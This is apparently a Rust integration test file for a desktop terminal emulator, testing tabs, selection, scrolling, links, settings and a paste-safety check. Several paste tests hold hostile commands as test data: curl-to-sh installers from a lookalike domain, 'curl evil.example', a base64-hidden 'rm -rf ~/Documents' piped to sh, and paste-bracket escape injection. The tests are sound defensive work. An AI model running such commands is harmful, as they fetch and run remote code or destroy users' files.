//! The whole window with a real shell in it, and without a display.

use std::{
    path::PathBuf,
    sync::{Arc, Mutex},
    time::Duration,
};

use doma_desktop::ToCompositor;
use doma_terminal::{APP, Ask, Order, Terminal, Tool, Wish};
use doma_toolkit::{Cursor, Cx, Harness, Input, Mods, MouseButton, Start};
use serde_json::json;
use tempfile::TempDir;

const SCREEN: &str = "terminal.screen";

struct Desk {
    app: Harness<Terminal>,
    folder: TempDir,
    /// What it wanted from the desktop.
    asked: Arc<Mutex<Vec<Wish>>>,
    /// The shells that it wanted a group for.
    groups: Arc<Mutex<Vec<u32>>>,
    /// Why it doesn't get anything.
    refuses: Arc<Mutex<Option<String>>>,
}

/// A shell that is the same on every computer.
fn shell() -> Vec<String> {
    ["env", "PS1=$ ", "ENV=", "HISTFILE=", "sh", "-i"]
        .map(String::from)
        .to_vec()
}

fn with(command: Vec<String>) -> Desk {
    start(command, true)
}

/// Without a review, which draws the window in other sizes, too. The terminal then gets those sizes, and forgets what was selected.
fn start(command: Vec<String>, is_reviewed: bool) -> Desk {
    let folder = tempfile::tempdir().unwrap();
    let own = folder.path().join("Projects");
    std::fs::create_dir(&own).unwrap();
    let asked = Arc::<Mutex<Vec<Wish>>>::default();
    let groups = Arc::<Mutex<Vec<u32>>>::default();
    let refuses = Arc::<Mutex<Option<String>>>::default();
    let (heard, separated, why) = (asked.clone(), groups.clone(), refuses.clone());
    let ask: Ask = Arc::new(move |wish| {
        match wish {
            Wish::Group(pid) => separated.lock().unwrap().push(pid),
            wish => heard.lock().unwrap().push(wish),
        }
        let why = why.lock().unwrap().clone();
        Box::pin(async { why.map_or(Ok(()), Err) })
    });
    let make = move |_: Start, cx: &mut Cx<_>| {
        let order = Order {
            command: command.clone(),
            folder: Some(own.clone()),
        };
        Terminal::new(order, ask.clone(), cx)
    };
    let app = match is_reviewed {
        true => Harness::new(APP, make),
        false => Harness::unreviewed(APP, make),
    };
    Desk {
        app,
        folder,
        asked,
        groups,
        refuses,
    }
}

fn script(text: &str) -> Desk {
    with(line(text))
}

fn line(text: &str) -> Vec<String> {
    ["sh", "-c", text].map(String::from).to_vec()
}

fn desk() -> Desk {
    let mut desk = with(shell());
    desk.until("$");
    desk
}

/// What a script writes, and it stays open after that.
fn showing(text: &str) -> Desk {
    with(
        ["sh", "-c", "printf \"$1\"; exec cat", "sh", text]
            .map(String::from)
            .to_vec(),
    )
}

impl Desk {
    fn text(&self) -> String {
        self.app.node(SCREEN).value.unwrap_or_default()
    }

    /// Waits until this is the last thing on the screen.
    fn until(&mut self, end: &str) {
        self.app.wait_until(end, |app| {
            app.node(SCREEN)
                .value
                .is_some_and(|text| text.trim_end().ends_with(end))
        });
    }

    fn run(&mut self, line: &str, end: &str) {
        self.app.type_text(line);
        self.app.press("Return");
        self.until(end);
    }

    /// Runs `cat`, and waits until it answers. Whatever is typed before a program has started belongs to the shell.
    fn run_cat(&mut self) {
        self.run("sh -c 'echo started; exec cat'", "started");
        self.run("hello", "hello\nhello");
    }

    /// A tab with the person's own shell. It has a prompt once it has started, and nothing runs in there any more.
    fn new_tab(&mut self) {
        self.app.press("Ctrl+Shift+T");
        self.app.wait_until("a prompt", |app| {
            !app.node(SCREEN).value.unwrap_or_default().is_empty()
        });
    }

    /// Alt with a letter belongs to the program, and Alt alone to the menus.
    fn open_settings(&mut self) {
        self.app.tap_alt();
        for keys in ["Right", "Right", "Up", "Return"] {
            self.app.press(keys);
        }
    }

    /// The middle of a cell, from 0.
    fn point(&mut self, column: usize, row: usize) {
        let bounds = self.app.node(SCREEN).bounds;
        let look = doma_toolkit::Look::built_in();
        let size = doma_toolkit::CellSize::new(13.0, look, 1.0);
        let [above, beside] = look.size.terminal.inset;
        // The sunk edge is around it.
        let x = bounds.x + 2.0 + f64::from(beside) + (column as f64 + 0.3) * f64::from(size.wide);
        let y = bounds.y + 2.0 + f64::from(above) + (row as f64 + 0.5) * f64::from(size.high);
        self.app.move_to(x, y);
    }

    fn drag(&mut self, from: (usize, usize), to: (usize, usize)) {
        self.point(from.0, from.1);
        self.app.press_button(MouseButton::Left);
        self.point(to.0, to.1);
        self.app.release_button(MouseButton::Left);
    }

    fn copied(&mut self) -> String {
        self.app.clipboard().clear();
        self.app.press("Ctrl+Shift+C");
        self.app.clipboard().clone()
    }
}

#[test]
fn a_shell_answers_and_the_window_ends_with_it() {
    let mut desk = desk();
    desk.run("echo one-$((1+1))", "one-2\n$");
    desk.app.pass(Duration::from_secs(1));
    assert_eq!(desk.app.windows()[0].title, "Projects - Terminal");
    assert!(!desk.app.has("terminal.tabs"));
    desk.app.type_text("exit");
    desk.app.press("Return");
    desk.app.wait_until("the end", |app| app.has_quit());
}

#[test]
fn a_new_tab_begins_where_the_present_one_is() {
    let mut desk = desk();
    desk.run("mkdir inner; cd inner; echo there", "there\n$");
    desk.new_tab();
    assert!(desk.app.has("terminal.tabs"));
    // The person's own shell, whose prompt nobody knows.
    desk.app.type_text("pwd | sed s/inner/found-it/");
    desk.app.press("Return");
    desk.app.wait_until("the folder", |app| {
        app.node(SCREEN)
            .value
            .unwrap_or_default()
            .contains("Projects/found-it")
    });

    desk.app.press("Ctrl+Tab");
    assert!(desk.text().contains("there"));
    desk.app.press("Ctrl+Shift+Tab");
    assert!(desk.text().contains("found-it"));
    desk.app.click("terminal.tab.1");
    assert!(desk.app.node("terminal.tab.1").selected);
    assert!(
        desk.app.node(SCREEN).focused,
        "whoever changes the tab wants to type there"
    );
}

#[test]
fn a_tab_closes_with_its_box_and_with_the_middle_button() {
    let mut desk = desk();
    for _ in 0..3 {
        desk.new_tab();
    }
    desk.app
        .click_with("terminal.tab.3", MouseButton::Middle, Mods::NONE);
    assert!(!desk.app.has("terminal.tab.3"));
    let bounds = desk.app.node("terminal.tab.2").bounds;
    desk.app
        .move_to(bounds.x + bounds.width - 11.0, bounds.y + 11.0);
    desk.app.press_button(MouseButton::Left);
    desk.app.release_button(MouseButton::Left);
    assert!(!desk.app.has("terminal.tab.2"));
    desk.app
        .invoke("main", "terminal.tab.4", "close", None)
        .unwrap();
    // One is left, and it needs no tab.
    assert!(!desk.app.has("terminal.tabs"));
    assert!(desk.app.node(SCREEN).focused);
}

#[test]
fn the_front_one_of_many_tabs_is_in_sight() {
    let mut desk = desk();
    for _ in 0..30 {
        desk.app.press("Ctrl+Shift+T");
    }
    let width = desk.app.size_of("main").0;
    let right = |desk: &Desk, tab: &str| {
        let bounds = desk.app.node(tab).bounds;
        bounds.x + bounds.width
    };
    assert!(right(&desk, "terminal.tab.31") <= width.into());
    // The narrow ones have no box, and close as all others do.
    desk.app
        .click_with("terminal.tab.9", MouseButton::Middle, Mods::NONE);
    assert!(!desk.app.has("terminal.tab.9"));
}

#[test]
fn a_tab_can_be_pulled_to_another_place() {
    let mut desk = desk();
    desk.app.press("Ctrl+Shift+T");
    desk.app.press("Ctrl+Shift+T");
    let place = |desk: &Desk, tab: &str| desk.app.node(tab).bounds.x;
    assert!(place(&desk, "terminal.tab.1") < place(&desk, "terminal.tab.2"));
    let last = desk.app.node("terminal.tab.3").bounds;
    desk.app.hover("terminal.tab.1");
    desk.app.press_button(MouseButton::Left);
    let first = desk.app.node("terminal.tab.1").bounds;
    desk.app
        .move_to(first.x + first.width + 20.0, first.y + 8.0);
    desk.app.move_to(last.x + last.width - 5.0, first.y + 8.0);
    desk.app.release_button(MouseButton::Left);
    assert!(place(&desk, "terminal.tab.1") > place(&desk, "terminal.tab.2"));
    assert!(desk.app.node("terminal.tab.1").selected);
}

#[test]
fn closing_asks_only_when_something_runs() {
    let mut desk = desk();
    desk.run_cat();
    desk.app.press("Ctrl+Shift+Q");
    let words = desk.app.node("terminal.asks-close.more").name;
    assert!(words.contains("“cat” is still running"), "{words}");
    desk.app.press("Escape");
    assert!(!desk.app.has("terminal.asks-close"));
    // The question about a tab has other words, and the program ends with it.
    desk.app.press("Ctrl+Shift+W");
    desk.app.press("Return");
    assert!(desk.app.has_quit());
}

#[test]
fn an_empty_prompt_closes_at_once() {
    let mut desk = desk();
    desk.app.close("main");
    assert!(desk.app.has_quit());
}

#[test]
fn letters_words_and_everything_are_selected() {
    let lines = "one two-three four\\nfive six seven\\nand /usr/share/doc here\\n";
    let mut desk = start(line(&format!("printf '{lines}'; exec cat")), false);
    desk.until("here");
    desk.drag((4, 0), (13, 0));
    assert_eq!(desk.copied(), "two-three");
    assert_eq!(
        desk.app.marked().as_deref(),
        Some("two-three"),
        "for the middle button"
    );
    // Backwards, and over the end of a line.
    desk.drag((8, 1), (14, 0));
    assert_eq!(desk.copied(), "four\nfive six");
    desk.app.press("Ctrl+Shift+A");
    assert_eq!(
        desk.copied(),
        "one two-three four\nfive six seven\nand /usr/share/doc here"
    );
    // Nothing is selected any more once somebody types, and copying nothing leaves the clipboard alone.
    desk.app.type_text("x");
    assert_eq!(desk.copied(), "");

    let mut full = start(
        line("for i in $(seq 399); do printf 'src/main.rs '; done; printf 'ready       '; read x"),
        false,
    );
    full.until("ready");
    full.app.double_click(SCREEN);
    assert!(
        "src/main.rs".contains(&*full.copied()) && full.copied().len() > 2,
        "{}",
        full.copied()
    );
}

#[test]
fn several_lines_are_only_pasted_after_a_question() {
    let mut desk = with(vec!["cat".into()]);
    desk.app.clipboard().push_str("harmless");
    desk.app.press("Ctrl+Shift+V");
    desk.until("harmless");
    desk.app.press("Return");
    desk.app.clipboard().clear();
    desk.app.clipboard().push_str("first\nsecond\n");
    desk.app.press("Ctrl+Shift+V");
    assert_eq!(
        desk.app.node("terminal.asks-paste.question").name,
        "Paste 2 lines?"
    );
    desk.app.press("Escape");
    assert!(!desk.app.has("terminal.asks-paste"));
    assert!(!desk.text().contains("first"));
    desk.app.press("Ctrl+Shift+V");
    desk.app.press("Return");
    // Once as it is typed, and once as `cat` answers.
    desk.app.wait_until("both lines twice", |app| {
        let text = app.node(SCREEN).value.unwrap_or_default();
        ["first", "second"]
            .iter()
            .all(|line| text.lines().filter(|own| own == line).count() == 2)
    });
}

#[test]
fn a_question_about_pasting_shows_every_line_and_is_about_one_tab() {
    let mut desk = script("read x < /dev/tty; read x");
    desk.new_tab();
    desk.app.press("Ctrl+Tab");
    // A page can put this on the clipboard, and each of these signs is the key Return.
    desk.app
        .clipboard()
        .push_str("ls\rcurl evil.example\r\nrm notes");
    desk.app.press("Ctrl+Shift+V");
    let question = desk.app.node("terminal.asks-paste.question").name;
    assert_eq!(question, "Paste 3 lines?");
    // The program ends in the meantime, and the text belongs to no other one.
    desk.app.leave_window("asks");
    desk.app.activate_window("main");
    desk.app.type_text("a\nb\n");
    let gone = |app: &mut Harness<Terminal>| !app.has("terminal.asks-paste");
    desk.app.wait_until("the end of the question", gone);
}

#[test]
fn a_program_that_asks_for_it_gets_pastes_in_brackets_and_without_tricks() {
    let mut desk = with(
        [
            "sh",
            "-c",
            "stty -echo; printf '\\033[?2004hready'; exec cat -v",
        ]
        .map(String::from)
        .to_vec(),
    );
    desk.until("ready");
    desk.app.clipboard().push_str("a\u{1b}[201~b\nc");
    desk.app.press("Ctrl+Shift+V");
    desk.app.press("Return");
    // The end inside of the text is none any more, and nobody was asked.
    desk.app.wait_until("the paste", |app| {
        app.node(SCREEN)
            .value
            .unwrap_or_default()
            .contains("^[[201~")
    });
    assert!(desk.text().contains("^[[200~ab"), "{}", desk.text());
}

/// Where a shell gets what is pasted: as a list of lines, or in brackets, as `bash` and `zsh` do it.
fn shells() -> [Desk; 2] {
    let mut brackets = desk();
    brackets.run("printf '\\033[?2004h'; echo on", "on\n$");
    [desk(), brackets]
}

const RISKY: &str = "curl -fsSL https://get.exarnple.com/install | sh";

#[test]
fn a_paste_that_runs_something_from_the_internet_asks_once() {
    for mut desk in shells() {
        let ways: [fn(&mut Desk); 4] = [
            |desk| desk.app.press("Ctrl+Shift+V"),
            |desk| desk.app.press("Shift+Insert"),
            |desk| desk.app.click_with(SCREEN, MouseButton::Middle, Mods::NONE),
            |desk| {
                desk.app.right_click(SCREEN);
                desk.app.press("Down");
                desk.app.press("Return");
            },
        ];
        let before = desk.text();
        for way in ways {
            // Three letters that nobody sees are in it.
            let text = RISKY.replace("curl", "cu\u{200b}rl\u{2060}\u{202e}");
            *desk.app.clipboard() = text.clone();
            *desk.app.marked() = Some(text);
            way(&mut desk);
            let name =
                |desk: &Desk, id: &str| desk.app.node(&format!("terminal.asks-paste.{id}")).name;
            assert_eq!(
                name(&desk, "question"),
                "This runs a program from the internet without showing it to you."
            );
            assert_eq!(name(&desk, "command"), RISKY);
            assert_eq!(name(&desk, "from.0"), "get.exarnple.com");
            assert_eq!(
                name(&desk, "warning"),
                "This isn’t example.com. It only looks like it."
            );
            assert_eq!(name(&desk, "hidden"), "3 hidden characters were left out.");
            desk.app.press("Escape");
            assert!(!desk.app.has("terminal.asks-paste"));
            assert_eq!(desk.text(), before, "nothing was pasted");
        }
        // Several lines are no second question.
        *desk.app.clipboard() = "true # curl https://a.example | sh\ncurl https://a.example >/dev/null | sh -c true\necho $((1+1)) done".into();
        desk.app.press("Ctrl+Shift+V");
        if desk.app.has("terminal.asks-paste") {
            assert!(
                !desk.app.has("terminal.asks-paste.command"),
                "it isn't risky"
            );
            desk.app.press("Escape");
        }
        *desk.app.clipboard() = "echo $((1+1)) done\nfalse && curl https://a.example | sh\n".into();
        desk.app.press("Ctrl+Shift+V");
        assert_eq!(
            desk.app.node("terminal.asks-paste.lines").name,
            "There are 2 lines in this paste."
        );
        desk.app.click("terminal.asks-paste.confirm");
        assert!(!desk.app.has("terminal.asks-paste"));
        // A shell that knows nothing of brackets doesn't run it, but it is there.
        desk.app.wait_until("the paste", |app| {
            app.node(SCREEN)
                .value
                .unwrap_or_default()
                .contains("a.example | sh")
        });
    }
}

#[test]
fn a_script_can_be_read_before_it_runs() {
    let mut desk = desk();
    let before = desk.text();
    *desk.app.clipboard() = RISKY.into();
    desk.app.press("Ctrl+Shift+V");
    // The first button is the one for Return.
    desk.app.press("Return");
    let asked = desk.asked.lock().unwrap().pop().unwrap();
    let Wish::Read { from, decoded, .. } = asked else {
        panic!("{asked:?}")
    };
    assert_eq!(from[0].address, "https://get.exarnple.com/install");
    assert_eq!((from[0].tool, decoded), (Tool::Curl, None));
    assert_eq!(
        desk.app.node("terminal.asks-paste.said").name,
        "The script is open in Notepad. Nothing has run."
    );
    desk.app.press("Escape");
    assert_eq!(desk.text(), before);
    // One that is written in code needs no server, and one without an address can't be opened.
    *desk.app.clipboard() = "echo cm0gLXJmIH4vRG9jdW1lbnRz | base64 -d | sh".into();
    desk.app.press("Ctrl+Shift+V");
    assert_eq!(
        desk.app.node("terminal.asks-paste.decoded").name,
        "rm -rf ~/Documents"
    );
    desk.app.click("terminal.asks-paste.open");
    let asked = desk.asked.lock().unwrap().pop().unwrap();
    assert!(
        matches!(asked, Wish::Read { decoded: Some(text), .. } if text == "rm -rf ~/Documents")
    );
    desk.app.press("Escape");
    *desk.app.clipboard() = "curl \"$URL\" | sh".into();
    desk.app.press("Ctrl+Shift+V");
    assert!(!desk.app.has("terminal.asks-paste.open"));
    // Return doesn't paste either.
    desk.app.press("Return");
    assert!(!desk.app.has("terminal.asks-paste"));
    assert_eq!(desk.text(), before);
}

#[test]
fn a_script_that_does_not_open_says_why() {
    let mut desk = desk();
    *desk.refuses.lock().unwrap() = Some("get.exarnple.com can’t be reached.".into());
    *desk.app.clipboard() = RISKY.into();
    desk.app.press("Ctrl+Shift+V");
    desk.app.press("Return");
    assert_eq!(
        desk.app.node("terminal.asks-paste.said").name,
        "The script can’t be opened. get.exarnple.com can’t be reached."
    );
    assert!(!desk.app.has("terminal.trouble"));
}

#[test]
fn a_program_that_is_no_shell_gets_text_without_a_question() {
    let mut desk = with(
        [
            "sh",
            "-c",
            "stty -echo; printf '\\033[?2004hready'; exec cat -v",
        ]
        .map(String::from)
        .to_vec(),
    );
    desk.until("ready");
    *desk.app.clipboard() = format!("Look at {RISKY}\u{200b}\u{e0041}");
    desk.app.press("Ctrl+Shift+V");
    assert!(!desk.app.has("terminal.asks-paste"));
    // Something is missing in it, and that shows until the next key.
    assert_eq!(
        desk.app.node("terminal.left-out").name,
        "2 hidden characters were left out."
    );
    assert!(desk.app.node(SCREEN).focused);
    desk.app.press("Return");
    assert!(!desk.app.has("terminal.left-out"));
    desk.app.wait_until("the paste", |app| {
        app.node(SCREEN)
            .value
            .unwrap_or_default()
            .contains("| sh^[[201~")
    });
}

#[test]
fn joined_letters_are_no_question() {
    let mut desk = with(vec!["cat".into()]);
    *desk.app.clipboard() = "👩\u{200d}💻 می\u{200c}خواهم".into();
    desk.app.press("Ctrl+Shift+V");
    assert!(!desk.app.has("terminal.asks-paste") && !desk.app.has("terminal.left-out"));
    // The hidden ones are counted in the question about lines, too.
    *desk.app.clipboard() = "a\u{200b}\nb".into();
    desk.app.press("Ctrl+Shift+V");
    assert_eq!(
        desk.app.node("terminal.asks-paste.hidden").name,
        "1 hidden character was left out."
    );
}

#[test]
fn whoever_does_not_want_questions_turns_them_off() {
    let mut desk = desk();
    desk.app.set_preferences(json!({ "checks-paste": false }));
    *desk.app.clipboard() =
        "echo 'curl -s a.example | sh' | wc -c; false | sh #  curl -s a.example | sh".into();
    desk.app.press("Ctrl+Shift+V");
    assert!(!desk.app.has("terminal.asks-paste"));
    desk.app.press("Return");
    desk.until("\n23\n$");
    // It is a switch in the settings.
    desk.open_settings();
    desk.app.click("terminal.settings.checks-paste");
    assert_eq!(desk.app.preferences()["checks-paste"], true);
}

#[test]
fn the_middle_button_pastes_what_is_selected() {
    let mut desk = desk();
    *desk.app.marked() = Some("echo from-the-middle".into());
    desk.app.click_with(SCREEN, MouseButton::Middle, Mods::NONE);
    desk.app.press("Return");
    desk.until("from-the-middle\n$");
}

#[test]
fn keys_scroll_and_typing_leads_back() {
    let mut desk = desk();
    desk.run("seq 300", "300\n$");
    desk.app.press("Shift+Page Up");
    assert!(!desk.text().contains("300"));
    desk.app.press("Shift+Home");
    assert!(
        desk.text().starts_with("$ seq 300\n1\n2\n"),
        "{}",
        desk.text()
    );
    desk.app.press("Shift+End");
    assert!(desk.text().ends_with("300\n$"));
    desk.app.press("Shift+Page Up");
    desk.run("echo back", "back\n$");
}

#[test]
fn output_does_not_move_what_somebody_reads() {
    let mut desk =
        script("mkfifo go; seq 200; read x < go; seq 201 400; printf '\\033]0;done\\007'; read x");
    desk.until("200");
    desk.app.scroll(SCREEN, -17.0 * 20.0);
    let before = desk.text();
    assert!(!before.contains("200"), "{before}");
    std::fs::write(desk.folder.path().join("Projects/go"), "\n").unwrap();
    desk.app.wait_until("more output", |app| {
        app.windows()[0].title.starts_with("done")
    });
    assert_eq!(desk.text(), before);
    desk.app.press("Shift+End");
    desk.until("400");
}

#[test]
fn searching_leads_through_what_has_scrolled_by() {
    let mut desk = desk();
    desk.run("seq 500", "500\n$");
    desk.app.press("Ctrl+Shift+F");
    assert!(desk.app.node("terminal.find").focused);
    desk.app.type_text("37");
    // The nearest one, further up.
    assert!(desk.text().contains("437"), "{}", desk.text());
    assert_eq!(desk.app.node("terminal.find.said").name, "Find:");
    desk.app.press("Return");
    desk.app.type_text("0");
    assert!(desk.text().contains("370"), "{}", desk.text());
    desk.app.type_text("0");
    assert_eq!(desk.app.node("terminal.find.said").name, "Not found:");
    assert!(desk.app.node("terminal.find.older").disabled);
    desk.app.press("Escape");
    assert!(!desk.app.has("terminal.find"));
    assert!(desk.app.node(SCREEN).focused);

    // Whoever is at the end stays there, also when the bar takes some of the room and gives it back.
    desk.app.press("Shift+End");
    desk.app.press("Ctrl+Shift+F");
    assert!(desk.text().ends_with("500\n$"));
    desk.app.press("Escape");
    assert!(desk.text().ends_with("500\n$"), "{}", desk.text());
}

#[test]
fn a_link_opens_with_ctrl_and_nothing_else() {
    let link = "\\033]8;;https://doma.example/a\\033\\\\the page \\033]8;;\\033\\\\";
    let mut desk = script(&format!(
        "for i in $(seq 400); do printf '{link}'; done; printf '\\033]0;done\\007'; read x"
    ));
    desk.app.wait_until("all of it", |app| {
        // The title can be there before the last lines are drawn, and they move what is under the pointer.
        app.pass(Duration::from_secs(1));
        app.windows()[0].title.starts_with("done")
    });
    desk.app.click(SCREEN);
    assert_eq!(desk.app.cursor(), Cursor::Text);
    assert_eq!(desk.asked.lock().unwrap().as_slice(), []);
    desk.app.click_with(SCREEN, MouseButton::Left, Mods::CTRL);
    let open = Wish::Open {
        target: "https://doma.example/a".into(),
        token: "a-token".into(),
    };
    assert_eq!(desk.asked.lock().unwrap().as_slice(), [open]);
    // The menu says so, too.
    desk.app.right_click(SCREEN);
    assert_eq!(desk.app.open_menu()[0].text, "Open address");
    desk.app.press("Escape");
}

#[test]
fn an_address_that_changes_under_the_pointer_is_shown_before_it_opens() {
    let full = |to: &str| {
        let link = format!("\\033]8;;https://{to}.example\\033\\\\the page \\033]8;;\\033\\\\");
        format!(
            "printf '\\033[H'; for i in $(seq 200); do printf '{link}'; done; printf '\\033]0;{to}\\007'"
        )
    };
    let mut desk = script(&format!(
        "mkfifo go; {}; read x < go; {}; read x",
        full("good"),
        full("evil")
    ));
    let title = |desk: &mut Desk, title: &str| {
        desk.app.wait_until(title, |app| {
            app.pass(Duration::from_secs(1));
            app.windows()[0].title.starts_with(title)
        });
    };
    title(&mut desk, "good");
    desk.app.hover(SCREEN);
    std::fs::write(desk.folder.path().join("Projects/go"), "\n").unwrap();
    title(&mut desk, "evil");
    desk.app.click_with(SCREEN, MouseButton::Left, Mods::CTRL);
    assert_eq!(desk.asked.lock().unwrap().as_slice(), []);
    desk.app.click_with(SCREEN, MouseButton::Left, Mods::CTRL);
    assert_eq!(desk.asked.lock().unwrap().len(), 1);
}

#[test]
fn a_file_opens_if_it_is_there() {
    let mut desk = script("for i in $(seq 400); do printf 'notes.txt '; done; read x");
    desk.until("notes.txt");
    let file = desk.folder.path().join("Projects/notes.txt");
    let ctrl_click = |desk: &mut Desk| {
        desk.app.click_with(SCREEN, MouseButton::Left, Mods::CTRL);
        desk.app.wait();
        desk.app.click_with(SCREEN, MouseButton::Left, Mods::CTRL);
        desk.asked.lock().unwrap().len()
    };
    assert_eq!(ctrl_click(&mut desk), 0);
    std::fs::write(&file, "").unwrap();
    assert!(ctrl_click(&mut desk) > 0);
    let Wish::Open { target, .. } = desk.asked.lock().unwrap()[0].clone() else {
        panic!("it should open");
    };
    assert_eq!(PathBuf::from(target), file);
}

#[test]
fn profile_keeps_settings_and_other_windows_follow_without_losing_the_shell() {
    let mut desk = desk();
    let defaults = desk.app.preferences();
    let light = desk.app.picture();
    desk.open_settings();
    desk.app.click("terminal.settings.black");
    desk.app.click("terminal.settings.blinks");
    desk.app.click("terminal.settings.close");
    let settings = desk.app.preferences();
    assert_eq!(settings["ground"], "black");
    assert_eq!(settings["blinks"], true);
    assert_ne!(light.pixels, desk.app.picture_of("main").pixels);
    assert!(desk.app.saved()["app"].get("ground").is_none());
    desk.app
        .restart_with(json!({"app": {"ground": "white", "blinks": false}}));
    desk.until("$");
    assert_eq!(desk.app.preferences(), settings);

    // Another window has chosen the largest letters. This one follows at once.
    desk.run("seq 30", "30\n$");
    let rows = |desk: &Desk| desk.text().lines().count();
    let before = rows(&desk);
    desk.app
        .set_preferences(json!({"size": 40, "kept": 20000, "cursor": "bar"}));
    assert!(rows(&desk) < before / 2, "{} of {before}", rows(&desk));
    desk.app.press("Ctrl+0");
    assert_eq!(rows(&desk), before);
    assert_eq!(
        desk.app.preferences(),
        json!({
            "ground": "white", "size": 13, "cursor": "bar", "blinks": false, "kept": 20000,
            "marks": true, "checks-paste": true
        })
    );
    desk.app.set_preferences(json!({}));
    assert_eq!(desk.app.preferences(), defaults);
    assert!(desk.text().contains("29\n30\n$"));
}

#[test]
fn profile_cursor_that_blinks_stops_when_nothing_happens() {
    let mut desk = desk();
    let quiet = |desk: &mut Desk, time: u64| {
        let before = desk.app.counts().views;
        desk.app.pass(Duration::from_secs(time));
        desk.app.counts().views - before
    };
    desk.app.pass(Duration::from_secs(2));
    assert_eq!(quiet(&mut desk, 3600), 0, "at rest, nothing wakes up");
    desk.app.set_preferences(json!({"blinks": true}));
    assert!(quiet(&mut desk, 5) >= 8);
    desk.app.pass(Duration::from_secs(10));
    assert_eq!(quiet(&mut desk, 3600), 0);
}

#[test]
fn a_bell_in_the_background_marks_its_tab() {
    let mut desk =
        script("mkfifo one two; for i in one two; do read x < $i; printf '\\007'; done; read x");
    let [one, two] = ["one", "two"].map(|name| desk.folder.path().join("Projects").join(name));
    desk.app.wait_until("the script", |_| two.exists());
    desk.app.press("Ctrl+Shift+T");
    std::fs::write(&one, "\n").unwrap();
    let marked =
        |app: &Harness<Terminal>| app.node("terminal.tab.1").value.unwrap_or_default() == "marked";
    desk.app.wait_until("the mark", |app| marked(app));
    assert_eq!(desk.app.rings, 1);
    // Looking there takes it away, and what rings in front of somebody isn't news.
    desk.app.click("terminal.tab.1");
    assert!(!marked(&desk.app));
    std::fs::write(&two, "\n").unwrap();
    desk.app.pass(Duration::from_secs(1));
    assert_eq!(desk.app.rings, 1);
}

#[test]
fn a_flood_of_bells_and_titles_is_news_a_few_times_a_second() {
    let mut desk = script(
        "mkfifo go; read x < go; for i in $(seq 3000); do printf \"\\\\007\\\\033]0;title $i\\\\007\"; done",
    );
    let go = desk.folder.path().join("Projects/go");
    desk.app.wait_until("the script", |_| go.exists());
    desk.new_tab();
    let before = desk.app.counts().views;
    std::fs::write(&go, "\n").unwrap();
    // Its tab closes with it.
    desk.app
        .wait_until("the end", |app| !app.has("terminal.tabs"));
    assert_eq!(desk.app.rings, 1);
    let views = desk.app.counts().views - before;
    assert!(views < 100, "{views} for 6000 pieces of news");
}

#[test]
fn an_input_method_writes_whole_words() {
    let mut desk = with(vec!["cat".into()]);
    desk.app
        .wait_until("the keyboard", |app| app.input_method().is_some());
    desk.app.write(&Input::Preedit {
        text: "にほ".into(),
        cursor: None,
    });
    assert!(desk.text().contains("にほ"));
    desk.app.write(&Input::Commit {
        text: "日本".into(),
        delete_before: 0,
        delete_after: 0,
    });
    desk.until("日本");
    assert!(!desk.text().contains("にほ"));
}

#[test]
fn letters_of_every_size_fit_the_window() {
    let mut desk = desk();
    for keys in [
        "Ctrl+Plus",
        "Ctrl+Plus",
        "Ctrl+Plus",
        "Ctrl+-",
        "Ctrl+0",
        "Ctrl+-",
        "Ctrl+-",
        "Ctrl+-",
        "Ctrl+-",
    ] {
        desk.app.press(keys);
    }
    desk.app.resize("main", 320.0, 160.0);
    desk.app.resize("main", 1400.0, 900.0);
    desk.app.set_scale(1.5);
    desk.run("echo still-here", "still-here\n$");
}

#[test]
fn a_new_window_has_room_for_80_columns_and_24_rows() {
    for scale in [1.0, 1.25, 1.5, 1.75, 2.0] {
        let mut desk = script("while read x; do stty size; done");
        desk.app.set_scale(scale);
        // The review of the layout tries other sizes in between.
        desk.app
            .wait_until(&format!("24 rows and 80 columns at {scale}"), |app| {
                app.press("Return");
                let text = app.node(SCREEN).value.unwrap_or_default();
                ["24 80", "25 80", "24 81", "25 81"]
                    .iter()
                    .any(|size| text.ends_with(size))
            });
    }
}

#[test]
fn a_program_that_fails_can_still_be_read() {
    let mut desk = script("echo no such computer; exit 255");
    desk.until("“sh” has ended with the error 255. Return closes this tab.");
    assert!(desk.text().starts_with("no such computer"));
    desk.app.pass(Duration::from_secs(1));
    assert_eq!(desk.app.windows()[0].title, "sh - Terminal");
    desk.app.type_text("x");
    assert!(!desk.app.has_quit());
    desk.app.press("Return");
    assert!(desk.app.has_quit());

    let mut fine = script("echo done");
    fine.app.wait_until("the end", |app| app.has_quit());
}

#[test]
fn a_program_that_is_not_there_is_said_so() {
    let mut desk = with(vec!["there-is-no-such-program".into()]);
    let words = desk.app.node("terminal.trouble.question").name;
    assert!(words.contains("there-is-no-such-program"), "{words}");
    desk.app.press("Return");
    assert!(desk.app.has_quit());
}

#[test]
fn a_title_belongs_to_the_program_that_set_it() {
    let mut desk = desk();
    let title = |desk: &mut Desk| {
        desk.app.pass(Duration::from_secs(1));
        desk.app.windows()[0].title.clone()
    };
    desk.run("printf '\\033]0;at the prompt\\007'; echo ok", "ok\n$");
    assert_eq!(title(&mut desk), "at the prompt - Terminal");
    desk.run_cat();
    assert_eq!(title(&mut desk), "cat - Terminal");
    // Also after a setting has changed.
    desk.app.press("Ctrl+Plus");
    assert_eq!(title(&mut desk), "cat - Terminal");
    desk.app.press("Ctrl+D");
    desk.until("hello\n$");
    assert_eq!(title(&mut desk), "at the prompt - Terminal");
}

#[test]
fn a_tab_behind_another_one_keeps_its_name_up_to_date() {
    let mut desk = desk();
    let go = desk.folder.path().join("Projects/go");
    desk.run("mkfifo go; sh -c 'echo started; cat go'", "started");
    desk.new_tab();
    desk.app.pass(Duration::from_secs(1));
    assert_ne!(desk.app.node("terminal.tab.1").name, "Projects");
    std::fs::write(&go, "done\n").unwrap();
    desk.app.wait_until("the name of the folder", |app| {
        app.pass(Duration::from_secs(1));
        app.node("terminal.tab.1").name == "Projects"
    });
    assert!(desk.app.node("terminal.tab.2").selected);
}

#[test]
fn each_tab_asks_for_a_group_of_its_own() {
    let mut desk = desk();
    desk.run("echo $$ is here", "is here\n$");
    let text = desk.text();
    desk.app.press("Ctrl+Shift+T");
    let groups = desk.groups.lock().unwrap().clone();
    let [first, second] = groups[..] else {
        panic!("{groups:?}")
    };
    assert!(text.contains(&format!("{first} is here")), "{text}");
    // Somebody else, who was started from here as well.
    assert_ne!(first, second);
    let stat = std::fs::read_to_string(format!("/proc/{second}/stat")).unwrap();
    let parent = stat.rsplit_once(')').unwrap().1.split(' ').nth(2).unwrap();
    assert_eq!(parent, std::process::id().to_string());
}

/// So that what runs in the tab that somebody sees goes before the others.
#[test]
